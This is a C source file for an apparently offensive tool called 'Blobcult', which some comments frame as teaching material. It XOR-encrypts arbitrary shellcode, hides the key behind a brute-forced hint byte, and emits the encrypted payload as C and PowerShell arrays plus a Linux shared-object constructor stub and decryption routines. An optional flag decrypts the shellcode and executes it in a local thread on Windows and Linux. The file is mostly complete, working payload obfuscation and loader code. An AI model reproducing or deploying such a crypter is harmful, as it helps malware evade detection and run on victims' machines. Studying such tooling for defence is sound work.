#include "include/utils.h"
#include "include/crypto.h"
#include "include/terminal.h"
#include "include/banners.h"
#include "include/io.h"
#include "include/random.h"

#ifdef _WIN32
#include <io.h>
#include <fcntl.h>
#else
#include <pthread.h>
#include <sys/mman.h>
#endif

/* Size of a boolean option flag, including NUL (e.g. "-ps"). */
#define OPTIONAL_ARGUMENT_SIZE (SIZE_T)4

/* First index in argv[] that may hold an optional flag (after key/in/out). */
#define FIRST_OPTION_ARG 4

/* gen-SIZE grammar: "gen-" (case-insensitive) followed by 1-4 decimal digits.
 * Max key size matches the historical 4-digit/8-char limit. */
#define BLOBCULT_GEN_PREFIX      "gen-"
#define BLOBCULT_GEN_PREFIX_LEN  4
#define BLOBCULT_GEN_MAX_DIGITS  4
#define BLOBCULT_MAX_KEY_SIZE    ((SIZE_T)9999)

/* A boolean command-line option. */
typedef struct BOOL_OPTION {
    char Flag[OPTIONAL_ARGUMENT_SIZE];
    BOOL Active;
} OPT, * POPT;

/* Options laid out as an array-addressable struct so they can be iterated. */
typedef struct _OPTIONS_LIST {
    OPT PrintPlainText;
    OPT QuietMode;
    OPT TestPayload;
    OPT CArrayOnly;
#ifdef _WIN32
    OPT PowerShellOnly;
#else
    OPT SharedObjectOnly;
#endif
} OPTIONS_LIST, * POPTIONS_LIST;

#define OPTIONS_COUNT (sizeof(OPTIONS_LIST) / sizeof(OPT))

/*
    Recover the plaintext key by brute-forcing the single XOR byte: find the
    byte that turns EncryptedKey[0] into the known HintByte, then undo the
    position-dependent transform across the whole key.

    Returns a newly allocated key (caller frees), or NULL on alloc failure or
    if no byte reproduces the hint (bounded to 256 tries — never loops forever).
*/
PBYTE DecryptKey(BYTE HintByte, PBYTE EncryptedKey, SIZE_T KeySize) {
    PBYTE OriginalKey = malloc(KeySize);
    if (!OriginalKey) { return NULL; }

    BOOL found = FALSE;
    BYTE KeyByte = 0;
    for (int b = 0; b <= 0xFF; b++) {          /* bounded: BYTE wraps, so iterate ints */
        if ((BYTE)(EncryptedKey[0] ^ (BYTE)b) == HintByte) {
            KeyByte = (BYTE)b;
            found = TRUE;
            break;
        }
    }
    if (!found) { free(OriginalKey); return NULL; }

    for (SIZE_T i = 0; i < KeySize; i++) {
        OriginalKey[i] = (BYTE)((EncryptedKey[i] ^ KeyByte) - i);
    }
    return OriginalKey;
}

#ifdef _WIN32

/*
    Decrypt key + shellcode and execute locally to validate the payload works.
    Returns TRUE only if the shellcode thread was created and joined.
*/
BOOL TestPayload(PBYTE EncryptedShellcode, PBYTE EncryptedKey, SIZE_T PayloadSize, SIZE_T KeySize, BYTE HintByte) {
    HANDLE hThread = NULL;
    PBYTE  DecryptedKey = NULL;
    DWORD  dwThreadId = 0, dwOldProtection = 0;

    info("Testing payload."); info("Decrypting Key");
    if (!(DecryptedKey = DecryptKey(HintByte, EncryptedKey, KeySize))) {
        error("Failed to decrypt key."); return FALSE;
    }
    info("Key decrypted sucessfully. Decrypting payload.");
    Xor(EncryptedShellcode, PayloadSize, DecryptedKey, KeySize);
    free(DecryptedKey);

    /* Allocate dedicated executable memory and apply W^X: never map RWX.
     * NOTE: the old approach VirtualProtect-ed the malloc() buffer directly,
     * which is wrong -- it flips protection on whole pages that also hold other
     * heap data. A private VirtualAlloc region is the correct, teachable pattern. */
    PVOID pExec = VirtualAlloc(NULL, PayloadSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pExec) { apierror("VirtualAlloc"); return FALSE; }
    memcpy(pExec, EncryptedShellcode, PayloadSize);

    /* RW -> RX: executable but no longer writable. An RX flip on a private,
     * unbacked region is itself an EDR signal -- discuss with students. */
    if (!VirtualProtect(pExec, PayloadSize, PAGE_EXECUTE_READ, &dwOldProtection)) {
        apierror("VirtualProtect"); VirtualFree(pExec, 0, MEM_RELEASE); return FALSE;
    }

    info("Decrypted payload. Executing payload in local thread.");
    if (!(hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)pExec, NULL, 0, &dwThreadId))) {
        apierror("CreateThread"); VirtualFree(pExec, 0, MEM_RELEASE); return FALSE;
    }
    info("Created thread %ld. Waiting for it to finish...", dwThreadId);
    fflush(stdout);                             /* keep output if the payload crashes */

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    VirtualFree(pExec, 0, MEM_RELEASE);
    info("Shellcode completed execution in style!");
    return TRUE;
}

#else /* POSIX / Linux */

typedef struct PAYLOAD_CONTEXT {
    void (*Entry)(void);
} PAYLOAD_CONTEXT;

static void* PayloadThread(void* Arg) {
    ((PAYLOAD_CONTEXT*)Arg)->Entry();
    return NULL;
}

/*
    Decrypt key + shellcode and execute locally to validate the payload works.
    Linux equivalent of the Win32 loader: anonymous mmap RW, copy the decoded
    payload in, mprotect RX, then call it from a pthread. Never maps RWX.
    Returns TRUE only if the thread was created and joined.
*/
BOOL TestPayload(PBYTE EncryptedShellcode, PBYTE EncryptedKey, SIZE_T PayloadSize, SIZE_T KeySize, BYTE HintByte) {
    pthread_t Thread;
    PAYLOAD_CONTEXT Context;
    PBYTE DecryptedKey = NULL;

    info("Testing payload."); info("Decrypting Key");
    if (!(DecryptedKey = DecryptKey(HintByte, EncryptedKey, KeySize))) {
        error("Failed to decrypt key."); return FALSE;
    }
    info("Key decrypted sucessfully. Decrypting payload.");
    Xor(EncryptedShellcode, PayloadSize, DecryptedKey, KeySize);
    free(DecryptedKey);

    /* W^X: anonymous RW mapping, copy, then flip to RX. The mmap ->
     * mprotect(PROT_EXEC) transition is the Linux behavioral signal. */
    void* pExec = mmap(NULL, PayloadSize, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (pExec == MAP_FAILED) { apierror("mmap"); return FALSE; }
    memcpy(pExec, EncryptedShellcode, PayloadSize);

    if (mprotect(pExec, PayloadSize, PROT_READ | PROT_EXEC) != 0) {
        apierror("mprotect");
        munmap(pExec, PayloadSize);
        return FALSE;
    }

#if defined(__GNUC__)
    __builtin___clear_cache((char*)pExec, (char*)pExec + PayloadSize);
#endif

    info("Decrypted payload. Executing payload in local thread.");
    Context.Entry = (void (*)(void))pExec;
    int ThreadError = pthread_create(&Thread, NULL, PayloadThread, &Context);
    if (ThreadError != 0) {
        error("pthread_create failed: %s", strerror(ThreadError));
        munmap(pExec, PayloadSize);
        return FALSE;
    }
    info("Created thread. Waiting for it to finish...");
    fflush(stdout);                             /* keep output if the payload crashes */

    pthread_join(Thread, NULL);
    munmap(pExec, PayloadSize);
    info("Shellcode completed execution in style!");
    return TRUE;
}

/* Return a heap-allocated C string literal (quoted, escaped) for Path. */
static char* MakeQuotedCString(const char* Path) {
    SIZE_T Cap = strlen(Path) * 4 + 3;
    char* Out = (char*)malloc(Cap);
    if (!Out) { return NULL; }

    SIZE_T o = 0;
    Out[o++] = '"';
    for (const unsigned char* p = (const unsigned char*)Path; *p; p++) {
        switch (*p) {
            case '\\': Out[o++] = '\\'; Out[o++] = '\\'; break;
            case '"':  Out[o++] = '\\'; Out[o++] = '"';  break;
            case '\n': Out[o++] = '\\'; Out[o++] = 'n';  break;
            case '\r': Out[o++] = '\\'; Out[o++] = 'r';  break;
            case '\t': Out[o++] = '\\'; Out[o++] = 't';  break;
            default:
                if (*p < 0x20 || *p == 0x7F) {
                    o += (SIZE_T)sprintf(Out + o, "\\%03o", *p);
                } else {
                    Out[o++] = (char)*p;
                }
        }
    }
    Out[o++] = '"';
    Out[o] = '\0';
    return Out;
}

#endif

/*
    Parse optional flags (argv[FIRST_OPTION_ARG..]) and set the matching option
    Active. Each argument is matched against a fresh scan of the option list.
*/
VOID SetOptionalArguments(POPTIONS_LIST pOptionsList, int argc, CHAR* argv[]) {
    for (int i = FIRST_OPTION_ARG; i < argc; i++) {
        if (strlen(argv[i]) >= OPTIONAL_ARGUMENT_SIZE) { continue; }

        POPT opt = (POPT)pOptionsList;          /* reset to first option per argument */
        for (SIZE_T j = 0; j < OPTIONS_COUNT; j++, opt++) {
            if (strcmp(opt->Flag, argv[i]) == 0) {
                opt->Active = TRUE;
                break;
            }
        }
    }
}

/* Case-insensitive check for the "gen-" command prefix. */
static BOOL HasGenPrefix(const CHAR* Arg) {
    static const CHAR Prefix[] = BLOBCULT_GEN_PREFIX;
    for (SIZE_T i = 0; i < BLOBCULT_GEN_PREFIX_LEN; i++) {
        if (Arg[i] == '\0' || tolower((unsigned char)Arg[i]) != Prefix[i]) { return FALSE; }
    }
    return TRUE;
}

/* Parse "gen-SIZE": 1-4 ASCII decimal digits with value 1..BLOBCULT_MAX_KEY_SIZE.
 * Caller must check HasGenPrefix() first. */
static BOOL ParseKeySize(const CHAR* Arg, SIZE_T* OutKeySize) {
    const CHAR* Digits = Arg + BLOBCULT_GEN_PREFIX_LEN;
    if (*Digits == '\0') { return FALSE; }

    SIZE_T Value = 0;
    SIZE_T DigitCount = 0;
    for (; *Digits != '\0'; Digits++) {
        if (*Digits < '0' || *Digits > '9') { return FALSE; }
        if (++DigitCount > BLOBCULT_GEN_MAX_DIGITS) { return FALSE; }
        Value = Value * 10 + (SIZE_T)(*Digits - '0');
    }
    if (Value == 0 || Value > BLOBCULT_MAX_KEY_SIZE) { return FALSE; }
    *OutKeySize = Value;
    return TRUE;
}

int main(int argc, char* argv[]) {
#ifdef _WIN32
    SetConsoleOutputCP(CP_UTF8);                 /* render the banner's box-drawing/Ø glyphs */

    /* When stdout is redirected (file/pipe), text mode makes the CRT scan every
     * dumped byte looking for '\n' to expand into "\r\n" -- ~140 ms per 45 MB.
     * Binary mode skips that scan; an interactive console keeps text mode. */
    DWORD ConsoleMode;
    if (!GetConsoleMode(GetStdHandle(STD_OUTPUT_HANDLE), &ConsoleMode)) {
        _setmode(_fileno(stdout), _O_BINARY);
    }
#endif
    setvbuf(stdout, NULL, _IOFBF, 1 << 20);      /* one big buffer for multi-MB hex dumps */
    fprintf(stderr, "%s", Banner);               /* diagnostics/banner -> stderr */

    if (argc < 4) {
        fprintf(stderr, "%s", Usage);
        return BLOBCULT_EXIT_USAGE;
    }

    OPTIONS_LIST OptList = {
        .PrintPlainText  = { "-p",  FALSE },    /* print plaintext key & shellcode  */
        .QuietMode       = { "-q",  FALSE },    /* suppress shellcode output        */
        .TestPayload     = { "-t",  FALSE },    /* execute payload locally          */
        .CArrayOnly      = { "-c",  FALSE },    /* emit only the C array            */
#ifdef _WIN32
        .PowerShellOnly  = { "-ps", FALSE },    /* emit only the PowerShell array   */
#else
        .SharedObjectOnly = { "-so", FALSE },   /* emit only the Linux .so stub     */
#endif
    };

    if (argc >= 5) {
        SetOptionalArguments(&OptList, argc, argv);
    }

#ifdef _WIN32
    for (int i = FIRST_OPTION_ARG; i < argc; i++) {
        if (strcmp(argv[i], "-so") == 0) {
            error("-so is Linux-only; use -ps for the PowerShell array.");
            return BLOBCULT_EXIT_USAGE;
        }
    }
    /* Default is both output formats; -c / -ps narrow it to one. */
    BOOL ShowBoth = !OptList.CArrayOnly.Active && !OptList.PowerShellOnly.Active;
    BOOL ShowCArray = ShowBoth || OptList.CArrayOnly.Active;
    BOOL ShowPowerShell = ShowBoth || OptList.PowerShellOnly.Active;
#else
    for (int i = FIRST_OPTION_ARG; i < argc; i++) {
        if (strcmp(argv[i], "-ps") == 0) {
            error("-ps is Windows-only; use -so for the Linux .so constructor stub.");
            return BLOBCULT_EXIT_USAGE;
        }
    }
    /* Default is both output formats; -c / -so narrow it to one. */
    BOOL ShowBoth = !OptList.CArrayOnly.Active && !OptList.SharedObjectOnly.Active;
    BOOL ShowCArray = ShowBoth || OptList.CArrayOnly.Active;
    BOOL ShowStub = ShowBoth || OptList.SharedObjectOnly.Active;
#endif

    /* argv[1] is either "gen-SIZE" (generate a key) or the literal key to use. */
    CHAR*  KeyCommand       = argv[1];
    SIZE_T KeyCommandLength = 0;
    LPCSTR lpShellcodeFile  = argv[2];
    LPCSTR lpOutFileName    = argv[3];

    BYTE   HintByte   = (BYTE)KeyCommand[0];    /* default: first byte of a user key */
    BYTE   KeyByte    = 0;
    PBYTE  EncryptedKey = NULL, OriginalKey = NULL, EncryptedShellcode = NULL;
    SIZE_T KeySize    = 0;
    BOOL   GenKey     = FALSE;
    PVOID  pShellcode = NULL;
    SIZE_T ShellcodeSize = 0;
    int    rc = BLOBCULT_EXIT_RUNTIME;           /* failure default; set OK on full success */

    if (HasGenPrefix(KeyCommand)) {
        GenKey = TRUE;

        if (!ParseKeySize(KeyCommand, &KeySize)) {
            error("Invalid key size '%s'. Use gen-<1-%zu> (e.g. gen-32, gen-128, gen-1024).",
                  KeyCommand, BLOBCULT_MAX_KEY_SIZE);
            return BLOBCULT_EXIT_USAGE;
        }
        info("Key generation command received. A key of %zu bytes will be created.", KeySize);

        OriginalKey = (PBYTE)malloc(KeySize);
        if (!OriginalKey) {
            error("Failed to allocate %zu bytes for key.", KeySize);
            return BLOBCULT_EXIT_RUNTIME;
        }

        if (!FillRandomBytes(&HintByte, 1)) {
            error("Failed to generate random hint byte.");
            goto cleanup;
        }
        if (!CreateEncryptedKey(HintByte, KeySize, &EncryptedKey, &OriginalKey)) {
            error("Failed to generate random encrypted key.");
            goto cleanup;
        }
        info("Encrypted %zu byte key. Hint byte is 0x%02X", KeySize, HintByte);
    } else {
        KeyCommandLength = strlen(KeyCommand);
        info("%s will be used as the encryption key. Key is %zu bytes. Hint byte is 0x%02X",
             KeyCommand, KeyCommandLength, HintByte);
        if (!(EncryptedKey = EncryptKey(KeyCommand, KeyCommandLength, &KeyByte))) {
            error("Failed to encrypt key.");
            return BLOBCULT_EXIT_RUNTIME;
        }
        info("Encrypted key with byte 0x%02X.", KeyByte);
        OriginalKey = (PBYTE)KeyCommand;        /* borrowed: argv, not freed */
        KeySize = KeyCommandLength;
    }

    if (!(pShellcode = ReadFileContents(lpShellcodeFile, &ShellcodeSize))) {
        rc = BLOBCULT_EXIT_IO;
        goto cleanup;
    }

    if (!(EncryptedShellcode = malloc(ShellcodeSize))) {
        error("Failed to allocate a buffer for the shellcode."); goto cleanup;
    }
    memcpy(EncryptedShellcode, pShellcode, ShellcodeSize);
    Xor(EncryptedShellcode, ShellcodeSize, OriginalKey, KeySize);
    info("Encrypted %zu bytes of shellcode with %zu byte key", ShellcodeSize, KeySize);

    if (!WriteFileContents(lpOutFileName, EncryptedShellcode, ShellcodeSize)) {
        rc = BLOBCULT_EXIT_IO;
        goto cleanup;
    }
    info("Wrote encrypted shellcode to %s", lpOutFileName);
    if (!WriteFileContents("Key.bin", EncryptedKey, KeySize)) {
        rc = BLOBCULT_EXIT_IO;
        goto cleanup;
    }
    info("Wrote key to Key.bin");

    info("Displaying payload components.");
    if (OptList.PrintPlainText.Active) {
        printf("\n<><><><><><><><><><><><><><><><><><> Plaintext Components <><><><><><><><><><><><><><><><><><>\n");
        PrintHexArray(OriginalKey, KeySize, "key");
        if (!OptList.QuietMode.Active && ShowCArray) {
            PrintHexArray(pShellcode, ShellcodeSize, "shellcode");
        }
    }
    printf("\n<><><><><><><><><><><><><><><><><><> Encrypted Components <><><><><><><><><><><><><><><><><><>");
    PrintHexArray(EncryptedKey, KeySize, "key");
    if (!OptList.QuietMode.Active) {
        if (ShowCArray) { PrintHexArray(EncryptedShellcode, ShellcodeSize, "shellcode"); }
#ifdef _WIN32
        if (ShowPowerShell) { PrintShellcodePowerShell(EncryptedShellcode, ShellcodeSize); }
#endif
    }
#ifndef _WIN32
    /* The .so stub is small loader code, not a shellcode dump, so it is still
     * emitted in quiet mode (e.g. `gen-32 payload.bin out.bin -q -so`). */
    if (ShowStub) {
        char* QuotedPath = MakeQuotedCString(lpOutFileName);
        if (!QuotedPath) {
            error("Out of memory emitting the Linux .so stub.");
        } else {
            printf(LinuxConstructorStub, QuotedPath, (unsigned)HintByte);
            free(QuotedPath);
        }
    }
#endif

    printf("\n");
    printf(KeyDecryptionFunction, KeySize, HintByte);
    printf("\n");
    printf(XorFunction, ShellcodeSize, KeySize);
    printf("\n");

    if (OptList.TestPayload.Active) {
        if (!TestPayload(EncryptedShellcode, EncryptedKey, ShellcodeSize, KeySize, HintByte)) {
            rc = BLOBCULT_EXIT_RUNTIME;
            goto cleanup;
        }
    }

    rc = BLOBCULT_EXIT_OK;

cleanup:
    free(pShellcode);
    free(EncryptedShellcode);
    free(EncryptedKey);
    if (GenKey) { free(OriginalKey); }          /* in the user-key path this is argv */
    return rc;
}
